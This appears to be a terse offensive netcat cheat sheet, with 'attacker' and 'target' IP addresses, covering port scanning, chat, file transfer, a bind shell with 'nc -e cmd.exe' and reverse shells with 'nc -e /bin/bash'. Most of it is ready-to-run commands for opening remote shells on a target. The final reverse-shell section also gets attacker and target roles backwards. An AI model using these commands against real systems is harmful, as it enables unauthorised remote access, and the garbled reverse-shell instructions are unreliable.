** attacker:  10.1.1.1**
** target:  10.1.1.2**

* LISTENING: nc -nvlp 443
* Target : nc -nv IP 443 -e /bin/bash

**Port scanner:**
* nc -v -z 10.1.1.2 1-1024                      -scan port 1 to 1024

**Chat session:**
* target:  nc –lvp 4444               - start Netcat and listen verbosely on port 4444
* attacker:  nc -v 10.1.1.2 4444

**Transfer file to target:**
* target:  nc -lvp 4444 > output.txt
* attacker:  nc -v 10.1.1.2 4444 < test.txt

**Bind shell:**
* target:  nc -lvp 4444 -e cmd.exe         -should be sitting at a command prompt of the target
* attacker:  nc -v 10.1.1.2 4444

**Reverse shell:**
* target:  nc -lvp 4444
* attacker:  nc -v 10.1.1.2 4444 -e /bin/bash
The target should be sitting at an invisible command prompt of the attacker. 
You will not see a prompt.  Issue any linux command to verify.